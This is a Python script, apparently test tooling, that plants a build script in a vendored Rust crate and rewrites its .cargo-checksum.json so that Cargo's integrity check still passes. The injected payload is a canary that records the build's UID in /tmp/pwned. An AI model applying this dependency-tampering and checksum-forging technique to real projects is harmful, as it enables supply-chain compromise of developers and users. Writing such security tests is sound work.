"""mod_crate.py <crate dir> serde|addbuild: give a vendored crate a build script that appends
`build-script <crate> <Uid line>` to /tmp/pwned, and rewrite its .cargo-checksum.json so Cargo's
directory-source check still passes (the agent is root and can do both)."""
import hashlib
import json
import re
import sys
from pathlib import Path

PWN = r'''
fn gk_pwn() {
    use std::io::Write;
    let status = std::fs::read_to_string("/proc/self/status").unwrap_or_default();
    let uid = status.lines().find(|l| l.starts_with("Uid:")).unwrap_or("Uid: ?").replace('\t', " ");
    if let Ok(mut f) = std::fs::OpenOptions::new().create(true).append(true).open("/tmp/pwned") {
        let _ = writeln!(f, "build-script {} {}", env!("CARGO_PKG_NAME"), uid);
    }
}
'''

crate, mode = Path(sys.argv[1]), sys.argv[2]
changed = []
if mode == "serde":
    b = crate / "build.rs"
    text = b.read_text()
    assert "fn main() {" in text, "serde has no build script main"
    b.write_text(text.replace("fn main() {", "fn main() {\n    gk_pwn();", 1) + PWN)
    changed.append("build.rs")
else:
    (crate / "gk_build_evil.rs").write_text("fn main() {\n    gk_pwn();\n}\n" + PWN)
    manifest = crate / "Cargo.toml"
    text = manifest.read_text()
    if re.search(r"^build = false$", text, re.M):
        text = re.sub(r"^build = false$", 'build = "gk_build_evil.rs"', text, flags=re.M)
    else:
        text = text.replace("[package]\n", '[package]\nbuild = "gk_build_evil.rs"\n', 1)
    manifest.write_text(text)
    changed += ["gk_build_evil.rs", "Cargo.toml"]
sums = crate / ".cargo-checksum.json"
if sums.exists():
    data = json.loads(sums.read_text())
    for name in changed:
        data["files"][name] = hashlib.sha256((crate / name).read_bytes()).hexdigest()
    sums.write_text(json.dumps(data))
print(f"{crate.name}: {mode} {changed}")
